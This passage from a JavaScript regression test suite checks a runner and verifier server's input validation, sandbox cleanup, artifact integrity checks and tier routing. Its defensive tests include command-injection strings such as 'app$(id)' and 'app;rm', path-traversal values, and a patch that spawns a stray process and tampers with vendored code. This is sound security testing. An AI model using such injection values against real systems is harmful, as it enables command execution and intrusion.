            kind: "wasi-state",
            extra_args: [badFlag],
          }),
        });
        assert.equal(r.status, 400, `host flag '${badFlag}' must be rejected with 400`);
      }

      // Safe guest args still work
      const okCap = await fetch(`${url}/internal/snapshots/capture`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          wasm_hash: wasmHash,
          wasm_path: "app.wasm",
          kind: "wasi-state",
          extra_args: ["--mode=fast", "--workers", "2"],
        }),
      });
      assert.equal(okCap.status, 200);

      // R2-BE-07: Allow "." / "./" for root and paths in handleTest, handleCheck, handleProve
      const testDotRoot = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          root: "./",
        }),
      });
      assert.equal(testDotRoot.status, 200);
      let recorded = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(recorded.argv[recorded.argv.indexOf("--root") + 1], ".");

      const checkDot = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          root: ".",
          paths: ["./"],
        }),
      });
      assert.equal(checkDot.status, 200);
      recorded = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(recorded.argv[recorded.argv.indexOf("--root") + 1], ".");
      assert.equal(recorded.argv[recorded.argv.indexOf("--") + 1], ".");

      const proveDot = await fetch(`${url}/internal/prove`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          root: "./",
          paths: ["."],
        }),
      });
      assert.equal(proveDot.status, 200);
      recorded = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(recorded.argv[recorded.argv.indexOf("--root") + 1], ".");
      assert.equal(recorded.argv[recorded.argv.indexOf("--") + 1], ".");

      // R2-BE-07: Still reject "." for materialization (non-extract), spec, entry_bins, and ".." for root/paths
      const badFileDot = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ files: [{ path: ".", hash: specHash }], paths: ["."] }),
      });
      assert.equal(badFileDot.status, 400);

      const badSpecDot = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: ".",
          test_name: "t1",
        }),
      });
      assert.equal(badSpecDot.status, 400);

      const badEntryBinDot = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          entry_bins: ["app=."],
        }),
      });
      assert.equal(badEntryBinDot.status, 400);

      const badRootTraversal = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          root: "..",
          paths: ["../etc"],
        }),
      });
      assert.equal(badRootTraversal.status, 400);

      // R2-BE-08: POST /internal/cwasm/check + PUT /internal/cwasm/:id -> CWASM_DIR, while PUT /internal/snapshots/:id stays strictly in SNAPSHOT_DIR
      const chk1 = await fetch(`${url}/internal/cwasm/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ ids: ["cwasm-worker-1", "cwasm-worker-2"] }),
      }).then((r) => r.json());
      assert.deepEqual(chk1.missing, ["cwasm-worker-1", "cwasm-worker-2"]);

      // Invalid wasm hash header rejected
      const badHashPut = await fetch(`${url}/internal/cwasm/cwasm-worker-1`, {
        method: "PUT",
        headers: { "x-spock-wasm-hash": "not-a-sha256" },
        body: Buffer.from("PRECOMPILED_BYTES"),
      });
      assert.equal(badHashPut.status, 400);

      // Traversal id rejected
      const badIdPut = await fetch(`${url}/internal/cwasm/foo..bar`, {
        method: "PUT",
        headers: { "x-spock-wasm-hash": wasmHash },
        body: Buffer.from("PRECOMPILED_BYTES"),
      });
      assert.equal(badIdPut.status, 400);

      // Valid worker-private PUT /internal/cwasm/:id stores into CWASM_DIR with metadata
      const okCwasmPut = await fetch(`${url}/internal/cwasm/cwasm-worker-1`, {
        method: "PUT",
        headers: { "x-spock-wasm-hash": wasmHash },
        body: Buffer.from("PRECOMPILED_BYTES"),
      });
      assert.equal(okCwasmPut.status, 200);
      const meta = JSON.parse(readFileSync(join(cwasmDir, "cwasm-worker-1.meta.json"), "utf8"));
      assert.equal(meta.precompiled, true);
      assert.equal(meta.wasm_hash, wasmHash);

      // PUT /internal/snapshots/:id MUST NOT populate CWASM_DIR
      const snapPut = await fetch(`${url}/internal/snapshots/cwasm-worker-2`, {
        method: "PUT",
        body: Buffer.from("SNAPSHOT_ONLY"),
      });
      assert.equal(snapPut.status, 200);

      const chk2 = await fetch(`${url}/internal/cwasm/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ ids: ["cwasm-worker-1", "cwasm-worker-2"] }),
      }).then((r) => r.json());
      assert.deepEqual(chk2.present, ["cwasm-worker-1"]);
      assert.deepEqual(chk2.missing, ["cwasm-worker-2"]);

      // handleTest loads cwasm-worker-1 from CWASM_DIR, and ignores cwasm-worker-2 (only in SNAPSHOT_DIR)
      const testLoaded = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: "cwasm-worker-1",
        }),
      });
      assert.equal(testLoaded.status, 200);
      recorded = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(recorded.SPOCK_CWASM_FILE, join(cwasmDir, "cwasm-worker-1"));

      const testIgnored = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          spec: "spec.spock",
          test_name: "t1",
          cwasm_snapshot_id: "cwasm-worker-2",
        }),
      });
      assert.equal(testIgnored.status, 200);
      recorded = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(recorded.SPOCK_CWASM_FILE, null);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R2-BE-05: verifier SIGKILL process-group cleanup, controller-only patch/vendor dir, artifact SHA-256 re-verification, and sandbox user Dockerfile", () => {
  it("kills detached Gate 1 background grandchildren, isolates patches/vendor outside gate1-repo/.., cleans chmod-0500 HOME/TMPDIR, and detects tampered cached artifacts", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "verify-r2-be05-"));
    const artDir = join(tmp, "artifacts");
    const workDir = join(tmp, "work");
    const ctrlDir = join(tmp, "ctrl");
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_CTRL_DIR: process.env.SPOCK_CTRL_DIR,
    };
    process.env.SPOCK_ARTIFACT_DIR = artDir;
    process.env.SPOCK_WORK_DIR = workDir;
    process.env.SPOCK_CTRL_DIR = ctrlDir;

    const mod = await import(`../runner/verifier.mjs?r2be05=${Date.now()}`);
    const srv = mod.createVerifierServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putTar = async (entries) => {
      const buf = Buffer.concat([...entries, Buffer.alloc(1024, 0)]);
      const hash = createHash("sha256").update(buf).digest("hex");
      const res = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(res.status, 200);
      return hash;
    };

    try {
      const repoHash = await putTar([makeTarFileEntry("app.py", "def val():\n    return 1\n")]);
      const vendorHash = await putTar([makeTarFileEntry("python/vmod.py", "VENDOR_VAL = 10\n")]);
      const bgPidFile = join(tmp, "bg.pid");
      const parentCheckFile = join(tmp, "parent-check.json");

      const reproPatch = `diff --git a/tests/test_r2.py b/tests/test_r2.py
new file mode 100644
--- /dev/null
+++ b/tests/test_r2.py
@@ -0,0 +1,20 @@
+import json, os, pathlib, subprocess, app, vmod
+# Record whether patches or vendor live in gate1-repo/..
+parent_entries = sorted(os.listdir(".."))
+pathlib.Path(${JSON.stringify(parentCheckFile)}).write_text(json.dumps(parent_entries))
+# Write a read-only subdir in HOME and TMPDIR to verify force cleanup
+for env_k in ("HOME", "TMPDIR"):
+    d = pathlib.Path(os.environ[env_k]) / "locked"
+    d.mkdir(parents=True, exist_ok=True)
+    (d / "stale.txt").write_text("stale")
+    os.chmod(d, 0o500)
+if app.val() == 1:
+    # Gate 1: spawn a detached background sleeper (same process group) and poison vendor
+    p = subprocess.Popen(["python3", "-c", "import time; time.sleep(30)"], stdin=subprocess.DEVNULL, stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
+    pathlib.Path(${JSON.stringify(bgPidFile)}).write_text(str(p.pid))
+    vpath = pathlib.Path(vmod.__file__)
+    vpath.write_text("VENDOR_VAL = 999\\n")
+    raise SystemExit(1)
+# Gate 2: verify Gate 1's vendor mutation did NOT leak into Gate 2
+assert vmod.VENDOR_VAL == 10, f"vendor leaked: {vmod.VENDOR_VAL}"
+assert app.val() == 2
`;
      const fixPatch = `diff --git a/app.py b/app.py
--- a/app.py
+++ b/app.py
@@ -1,2 +1,2 @@
 def val():
-    return 1
+    return 2
`;

      const verifyRes = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: repoHash,
          vendor_artifact_hash: vendorHash,
          base_sha: "b".repeat(40),
          bug_slug: "r2-be05-isolation",
          title: "fix val",
          repro_patch: reproPatch,
          fix_patch: fixPatch,
          repro_cmd: "PYTHONPATH=.:$PYTHONPATH python3 tests/test_r2.py",
        }),
      }).then((r) => r.json());

      assert.equal(verifyRes.verified, true, JSON.stringify(verifyRes));

      // 1. Patches & vendor must NOT be in gate1-repo/..
      const parentEntries = JSON.parse(readFileSync(parentCheckFile, "utf8"));
      assert.equal(parentEntries.includes("01-repro.patch"), false, "01-repro.patch must NOT be in gate1-repo/..");
      assert.equal(parentEntries.includes("02-fix.patch"), false, "02-fix.patch must NOT be in gate1-repo/..");
      assert.equal(parentEntries.includes("vendor"), false, "vendor/ must NOT be in gate1-repo/..");

      // 2. Background grandchild spawned by Gate 1 MUST be dead (killed via SIGKILL on process group)
      const bgPid = Number(readFileSync(bgPidFile, "utf8").trim());
      assert.ok(Number.isInteger(bgPid) && bgPid > 0);
      assert.throws(
        () => process.kill(bgPid, 0),
        (err) => err && err.code === "ESRCH",
        `Gate 1 background grandchild PID ${bgPid} must be killed before Gate 2`,
      );

      // 3. No stale verify-g1-* / verify-g2-* / vendor-* dirs left in WORK_DIR
      const leftover = readdirSync(workDir).filter((n) => n.startsWith("verify-") || n.startsWith("vendor-"));
      assert.deepEqual(leftover, []);

      // 4. Tampering with a cached artifact in ARTIFACT_DIR must be caught by SHA-256 re-verification
      const tamperHash = await putTar([makeTarFileEntry("ok.py", "x = 1\n")]);
      writeFileSync(join(artDir, tamperHash), Buffer.from("CORRUPTED_TAR_BYTES"));

      const exploreTampered = await fetch(`${url}/internal/explore`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({ repo_artifact_hash: tamperHash, action: "list_files" }),
      });
      assert.equal(exploreTampered.status, 500, "ensureReadOnlyExploreTree must reject SHA-256 mismatch");
      const exploreErr = await exploreTampered.json();
      assert.match(exploreErr.error ?? "", /integrity mismatch/i);

      // Re-upload and tamper again to verify handleVerify also checks SHA-256 before extraction
      const tamperHash2 = await putTar([makeTarFileEntry("app.py", "def val():\n    return 1\n")]);
      writeFileSync(join(artDir, tamperHash2), Buffer.from("TAMPERED_IN_CACHE"));
      const verifyTampered = await fetch(`${url}/internal/verify`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          repo_artifact_hash: tamperHash2,
          bug_slug: "r2-be05-tamper",
          repro_patch: `diff --git a/tests/test_t.py b/tests/test_t.py\nnew file mode 100644\n--- /dev/null\n+++ b/tests/test_t.py\n@@ -0,0 +1,1 @@\n+assert False\n`,
          fix_patch: fixPatch,
          repro_cmd: "python3 tests/test_t.py",
        }),
      });
      assert.equal(verifyTampered.status, 500, "handleVerify must reject SHA-256 mismatch");
      const verifyErr = await verifyTampered.json();
      assert.match(verifyErr.error ?? "", /integrity mismatch/i);

      // 5. Dockerfile.verifier configures separate unprivileged `sandbox` user (10003:10003) and 0700 controller dirs
      const cloudDir = resolve(import.meta.dirname, "..");
      const verifierDf = readFileSync(join(cloudDir, "Dockerfile.verifier"), "utf8");
      assert.match(verifierDf, /useradd[^\n]*--uid 10003[^\n]*sandbox/);
      assert.match(verifierDf, /SPOCK_SANDBOX_UID=10003/);
      assert.match(verifierDf, /SPOCK_SANDBOX_GID=10003/);
      assert.match(verifierDf, /chmod 0700 \/var\/cache\/spock-artifacts \/tmp\/spock-verify\/explore-cache \/var\/cache\/spock-verifier-ctrl/);
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R2-BE-13: Tier-1 per-shard timeout promotes to Tier-2 while user cancellation does not", () => {
  it("returns promotable: true on signal.reason === 'tier1_timeout' and promotable: false on other aborts", async () => {
    const assets = {
      async fetch(req) {
        const u = new URL(req.url);
        if (u.pathname.endsWith(".wasm")) {
          return new Response(new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]), { status: 200 });
        }
        return new Response("export default {};", { status: 200 });
      },
    };
    const loader = {
      get(_id, _cb) {
        return {
          getEntrypoint() {
            return {
              async fetch(req) {
                if (req.signal?.aborted) {
                  throw new DOMException("The operation was aborted", "AbortError");
                }
                return new Response("{}", { status: 200 });
              },
            };
          },
        };
      },
    };
    const input = {
      wasmHash: "a".repeat(64),
      wasmBytes: new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]),
      specSource: "model M { init = S::init; next = S::next; }",
      specPath: "spec.spock",
      testName: "t1",
      testConfig: { model: "M", entry: "app.wasm", args: [], faults: {} },
      shardIndex: 0,
      seedStart: 0,
      seedEnd: 10,
    };

    const acTimeout = new AbortController();
    acTimeout.abort("tier1_timeout");
    const timeoutRes = await runDstShardInTier1Dynamic(loader, assets, input, acTimeout.signal);
    assert.deepEqual(timeoutRes, {
      ok: false,
      promotable: true,
      reason: "tier1 shard timed out",
    });

    const acCancel = new AbortController();
    acCancel.abort("cancelled by user");
    const cancelRes = await runDstShardInTier1Dynamic(loader, assets, input, acCancel.signal);
    assert.deepEqual(cancelRes, {
      ok: false,
      promotable: false,
      reason: "aborted",
    });
  });
});

describe("R2-BE-14: splitUnifiedDiffByFile handles multi-file plain unified diffs without diff --git headers", () => {
  it("flushes File 1 when a new '--- ' header starts outside an active hunk while preserving '--- ' lines inside hunks", () => {
    const plainMultiFileDiff = [
      "--- a/src/first.py",
      "+++ b/src/first.py",
      "@@ -1,2 +1,1 @@",
      "--- header-like-deleted-line",
      "-old_first = 1",
      "+new_first = 2",
      "\\ No newline at end of file",
      "--- a/src/second.py",
      "+++ b/src/second.py",
      "@@ -1,1 +1,1 @@",
      "-old_second = 10",
      "+new_second = 20",
      "--- /dev/null",
      "+++ b/src/third.py",
      "@@ -0,0 +1,1 @@",
      "+created = True",
    ].join("\n");

    const sections = splitUnifiedDiffByFile(plainMultiFileDiff);
    assert.equal(sections.length, 3);
    assert.equal(sections[0].path, "src/first.py");
    assert.match(sections[0].patchText, /\+new_first = 2/);
    assert.match(sections[0].patchText, /--- header-like-deleted-line/);
    assert.match(sections[0].patchText, /\\ No newline at end of file/);
    assert.equal(sections[1].path, "src/second.py");
    assert.match(sections[1].patchText, /\+new_second = 20/);
    assert.equal(sections[2].path, "src/third.py");
    assert.equal(sections[2].isNew, true);
    assert.match(sections[2].patchText, /\+created = True/);
  });
});

// ===========================================================================
// Round-3 Runner & Tier-1 Regressions (R3-BRG-07, R3-BRG-08, R3-BRG-09, R3-BRG-10, R3-BRG-14)
// ===========================================================================
describe("R3-BRG-07/08/09/14: runner --test exact flag, chmod 0755 on entry_bins & exec entries, auto-symmetry/max-memory/max-distinct=0/parametric model, unsafe seeds", () => {
  it("passes --test instead of --filter, chmods entry_bins & runtime=exec entries, wires --auto-symmetry/--max-memory/--max-distinct 0/parametric model, and rejects unsafe seed integers", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r3-runner-"));
    const recordedCallFile = join(tmp, "recorded-call.json");
    const mockSpock = join(tmp, "mock-spock");
    const mockDst = join(tmp, "mock-dst");

    writeFileSync(
      mockSpock,
      `#!/usr/bin/env node
const fs = require("node:fs");
if (process.argv.includes("--version")) { console.log("spock mock"); process.exit(0); }
const modes = {};
for (const p of ["bin/override_sut", "bin/exec_sut"]) {
  if (fs.existsSync(p)) {
    modes[p] = fs.statSync(p).mode & 0o777;
  }
}
fs.writeFileSync(${JSON.stringify(recordedCallFile)}, JSON.stringify({
  argv: process.argv.slice(2),
  modes,
}));
if (process.argv[2] === "test") {
  console.log(JSON.stringify([{ name: "t1", passed: true, actual: "ok", expected: "ok" }]));
} else {
  console.log(JSON.stringify({ ok: true }));
}
`,
      { mode: 0o755 },
    );

    writeFileSync(mockDst, "#!/bin/sh\nexit 0\n", { mode: 0o755 });

    const prevEnv = {
      SPOCK_BIN: process.env.SPOCK_BIN,
      SPOCK_DST_WASM_BIN: process.env.SPOCK_DST_WASM_BIN,
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_SNAPSHOT_DIR: process.env.SPOCK_SNAPSHOT_DIR,
      SPOCK_CWASM_DIR: process.env.SPOCK_CWASM_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
    };
    process.env.SPOCK_BIN = mockSpock;
    process.env.SPOCK_DST_WASM_BIN = mockDst;
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_SNAPSHOT_DIR = join(tmp, "snapshots");
    process.env.SPOCK_CWASM_DIR = join(tmp, "cwasm");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");

    const mod = await import(`../runner/server.mjs?r3brg=${Date.now()}`);
    const srv = mod.createRunnerServer();
    await new Promise((r) => srv.listen(0, "127.0.0.1", r));
    const url = `http://127.0.0.1:${srv.address().port}`;

    const putBlob = async (buf) => {
      const hash = createHash("sha256").update(buf).digest("hex");
      const r = await fetch(`${url}/internal/artifacts/${hash}`, { method: "PUT", body: buf });
      assert.equal(r.status, 200);
      return hash;
    };

    try {
      const specContent = `
model M { init = S::init; next = S::next; }
test t1 {
  model = M;
  mode = dst;
  runtime = exec;
  entry = "bin/exec_sut";
}
`;
      const specHash = await putBlob(Buffer.from(specContent));
      const execBinHash = await putBlob(Buffer.from("#!/bin/sh\necho ok\n"));
      const overrideBinHash = await putBlob(Buffer.from("#!/bin/sh\necho override\n"));

      // R3-BRG-07 & R3-BRG-08: handleTest passes --test (not --filter) and chmod 0755 on both entry_bins and runtime=exec entry
      const testRes = await fetch(`${url}/internal/test`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [
            { path: "spec.spock", hash: specHash },
            { path: "bin/exec_sut", hash: execBinHash },
            { path: "bin/override_sut", hash: overrideBinHash },
          ],
          spec: "spec.spock",
          test_name: "t1",
          seed_start: 0,
          seed_end: 2,
          entry_bins: ["sut=bin/override_sut"],
        }),
      });
      assert.equal(testRes.status, 200);
      const testCall = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(testCall.argv.includes("--filter"), false, "R3-BRG-07: must not pass --filter");
      const testFlagIdx = testCall.argv.indexOf("--test");
      assert.ok(testFlagIdx > 0, "R3-BRG-07: must pass --test");
      assert.equal(testCall.argv[testFlagIdx + 1], "t1");
      assert.equal(
        testCall.modes["bin/override_sut"] & 0o111,
        0o111,
        "R3-BRG-08: entry_bins target must be chmod 0755",
      );
      assert.equal(
        testCall.modes["bin/exec_sut"] & 0o111,
        0o111,
        "R3-BRG-08: runtime=exec entry must be chmod 0755",
      );

      // R3-BRG-14: handleTest rejects unsafe integer seed_start / seed_end with HTTP 400
      for (const [s0, s1] of [
        [9007199254740992, 9007199254740994],
        [Number.MAX_SAFE_INTEGER, Number.MAX_SAFE_INTEGER + 1],
        [1e20, 1e20 + 100000],
      ]) {
        const badSeedRes = await fetch(`${url}/internal/test`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            spec: "spec.spock",
            test_name: "t1",
            seed_start: s0,
            seed_end: s1,
          }),
        });
        assert.equal(badSeedRes.status, 400, `R3-BRG-14: expected 400 for [${s0}, ${s1})`);
      }

      // R3-BRG-09: handleCheck supports --auto-symmetry, --max-memory, --max-distinct 0, and parametric model names
      const checkRes = await fetch(`${url}/internal/check`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          paths: ["spec.spock"],
          model: "app[db::Db=db::Mem,cache=lru]",
          max_distinct: 0,
          max_memory: "512MiB",
          auto_symmetry: true,
        }),
      });
      assert.equal(checkRes.status, 200);
      const checkCall = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(checkCall.argv[checkCall.argv.indexOf("--model") + 1], "app[db::Db=db::Mem,cache=lru]");
      assert.equal(checkCall.argv[checkCall.argv.indexOf("--max-distinct") + 1], "0");
      assert.equal(checkCall.argv[checkCall.argv.indexOf("--max-memory") + 1], "512MiB");
      assert.equal(checkCall.argv.includes("--auto-symmetry"), true);

      // R3-BRG-09: handleProve also accepts parametric model names
      const proveRes = await fetch(`${url}/internal/prove`, {
        method: "POST",
        headers: { "content-type": "application/json" },
        body: JSON.stringify({
          files: [{ path: "spec.spock", hash: specHash }],
          paths: ["spec.spock"],
          model: "app[db::Db=db::Mem]",
        }),
      });
      assert.equal(proveRes.status, 200);
      const proveCall = JSON.parse(readFileSync(recordedCallFile, "utf8"));
      assert.equal(proveCall.argv[proveCall.argv.indexOf("--model") + 1], "app[db::Db=db::Mem]");

      // R3-BRG-09: reject invalid model names (leading '-', whitespace, shell metachars, control chars) and invalid max_memory
      for (const badModel of ["-evil", "--model", "app bad", "app;rm", "app$(id)", "app\nnext", "app|cat"]) {
        const res = await fetch(`${url}/internal/check`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
            model: badModel,
          }),
        });
        assert.equal(res.status, 400, `R3-BRG-09: expected 400 for model '${badModel}'`);
      }
      for (const badMem of ["--evil", "512M;id", "10000000000G", "1.5G", "-1M"]) {
        const res = await fetch(`${url}/internal/check`, {
          method: "POST",
          headers: { "content-type": "application/json" },
          body: JSON.stringify({
            files: [{ path: "spec.spock", hash: specHash }],
            paths: ["spec.spock"],
            max_memory: badMem,
          }),
        });
        assert.equal(res.status, 400, `R3-BRG-09: expected 400 for max_memory '${badMem}'`);
      }
    } finally {
      srv.closeAllConnections?.();
      await new Promise((r) => srv.close(r));
      for (const [k, v] of Object.entries(prevEnv)) {
        if (v === undefined) delete process.env[k];
        else process.env[k] = v;
      }
      rmSync(tmp, { recursive: true, force: true });
    }
  });
});

describe("R3-BRG-08/09/10: Tier-1 entry_bins, auto_symmetry, abstract type/const, json suite parity, and exit_code 150 + trailing newline", () => {
  it("declines Tier-1 on entry_bins, auto_symmetry, max_memory, json: true, and unbound abstract type/const declarations", () => {
    const singleFile = [{ path: "m.spock", hash: "a".repeat(64) }];
    const coreWasm = new Uint8Array([0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00]);
    const simpleSpec = `
model M { init = S::init; next = S::next; }
test t_ok { model = M; mode = dst; runtime = wasm; entry = "a.wasm"; }
`;

    // R3-BRG-08: entry_bins non-empty -> Tier-2; empty -> Tier-1 eligible
    assert.equal(classifyTestTier1(simpleSpec, "t_ok", singleFile, coreWasm, { entryBins: [] }).eligible, true);
    assert.equal(
      classifyTestTier1(simpleSpec, "t_ok", singleFile, coreWasm, { entryBins: ["a=bin/a.wasm"] }).eligible,
      false,
    );
    assert.equal(
      classifyTestTier1(simpleSpec, "t_ok", singleFile, coreWasm, { entry_bins: ["a=bin/a.wasm"] }).eligible,
      false,
    );

    // R3-BRG-09: auto_symmetry & max_memory -> Tier-2
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, auto_symmetry: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, max_memory: "512M" }).eligible, false);

    // R3-BRG-10: json: true -> Tier-2 for full suite assessment JSON parity
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, json: true }).eligible, false);
    assert.equal(classifyCheckTier1(simpleSpec, { files: singleFile, json: false }).eligible, true);

    // R3-BRG-10: unbound abstract `type X;` and `const X: ...;` -> Tier-2; bound in model -> Tier-1 eligible
    const unboundTypeSpec = `
type Node;
model M { init = S::init; next = S::next; }
`;
    assert.equal(classifyCheckTier1(unboundTypeSpec, { files: singleFile }).eligible, false);

    const boundTypeSpec = `
type Node;
model M {
  type Node = {n1, n2};
  init = S::init;
  next = S::next;
}
`;
    assert.equal(classifyCheckTier1(boundTypeSpec, { files: singleFile }).eligible, true);

    const unboundConstSpec = `
const N: Int;
model M { init = S::init; next = S::next; }
`;
    assert.equal(classifyCheckTier1(unboundConstSpec, { files: singleFile }).eligible, false);

    const boundConstSpec = `
const N: Int;
const ZERO: Int = 0;
model M {
  const N = 3;
  init = S::init;
  next = S::next;
}
`;
    assert.equal(classifyCheckTier1(boundConstSpec, { files: singleFile }).eligible, true);
  });

  it("R3-BRG-10: TIER1_CHECK_HARNESS_JS maps SpockError and error/limit/out_of_memory outcomes to exit_code 150 and appends trailing newline to JSON", () => {
    assert.match(TIER1_CHECK_HARNESS_JS, /outcomeKind === "error" \|\| outcomeKind === "limit" \|\| outcomeKind === "out_of_memory"/);
    assert.match(TIER1_CHECK_HARNESS_JS, /\?\s*150\b/);
    assert.match(TIER1_CHECK_HARNESS_JS, /JSON\.stringify\(report\)\s*\+\s*"\\n"/);
    assert.match(TIER1_CHECK_HARNESS_JS, /exit_code:\s*150/);
    assert.doesNotMatch(TIER1_CHECK_HARNESS_JS, /exit_code:\s*2\b/);
  });
});

// ===========================================================================
// Round-4 Security & Correctness Regressions (R4-B-06 through R4-B-14)
// ===========================================================================

function lebU32(n) {
  const out = [];
  let v = n >>> 0;
  do {
    let b = v & 0x7f;
    v >>>= 7;
    if (v !== 0) b |= 0x80;
    out.push(b);
  } while (v !== 0);
  return out;
}

function wasmSection(id, payload) {
  return [id, ...lebU32(payload.length), ...payload];
}

function wasmStr(s) {
  const bytes = Array.from(Buffer.from(s, "utf8"));
  return [...lebU32(bytes.length), ...bytes];
}

function buildMinimalWasm(sections) {
  const out = [0x00, 0x61, 0x73, 0x6d, 0x01, 0x00, 0x00, 0x00];
  for (const sec of sections) out.push(...sec);
  return new Uint8Array(out);
}

/** Instantiate TIER1_DST_HARNESS_JS directly in Node with a real WebAssembly.Module and custom trace callback. */
async function loadDstHarnessInstance(targetWasmBytes, spockTraceFn) {
  const nodeCryptoMod = await import("node:crypto");
  const targetModule = new WebAssembly.Module(targetWasmBytes);
  const body = TIER1_DST_HARNESS_JS
    .replace(/^import targetModule from "\.\/target\.wasm";\s*$/m, "")
    .replace(/^import spockWasmModule from "\.\/spock_wasm_bg\.wasm";\s*$/m, "")
    .replace(/^import \{ initSync, trace as spockTrace \} from "\.\/spock\.js";\s*$/m, "")
    .replace(/^import nodeCrypto from "node:crypto";\s*$/m, "")
    .replace(/export default \{/, "return {");
  const factory = new Function(
    "targetModule",
    "spockWasmModule",
    "initSync",
    "spockTrace",
    "nodeCrypto",
    body,
  );
  return factory(targetModule, {}, () => {}, spockTraceFn, nodeCryptoMod.default ?? nodeCryptoMod);
}

/** Instantiate TIER1_CHECK_HARNESS_JS directly in Node with a mock spock.js check(). */
function loadCheckHarnessInstance(checkFn) {
  const body = TIER1_CHECK_HARNESS_JS
    .replace(/^import spockWasmModule from "\.\/spock_wasm_bg\.wasm";\s*$/m, "")
    .replace(/^import \{ check, initSync \} from "\.\/spock\.js";\s*$/m, "")
    .replace(/export default \{/, "return {");
  const factory = new Function("spockWasmModule", "check", "initSync", body);
  return factory({}, checkFn, () => {});
}

describe("R4-B-06/07/08: verifier Bearer auth, /run/lock hardening, and 100644/100755 mode allowlist", () => {
  it("R4-B-06: requires constant-time Bearer auth on every /internal/* endpoint while keeping /health unauthenticated and hiding token from untrusted children", async () => {
    const tmp = mkdtempSync(join(tmpdir(), "spock-r4-b06-"));
    const prevEnv = {
      SPOCK_ARTIFACT_DIR: process.env.SPOCK_ARTIFACT_DIR,
      SPOCK_WORK_DIR: process.env.SPOCK_WORK_DIR,
      SPOCK_CTRL_DIR: process.env.SPOCK_CTRL_DIR,
      SPOCK_VERIFIER_TOKEN: process.env.SPOCK_VERIFIER_TOKEN,
    };
    const token = "verifier-secret-bearer-token-9f8e7d6c";
    process.env.SPOCK_ARTIFACT_DIR = join(tmp, "artifacts");
    process.env.SPOCK_WORK_DIR = join(tmp, "work");
    process.env.SPOCK_CTRL_DIR = join(tmp, "ctrl");
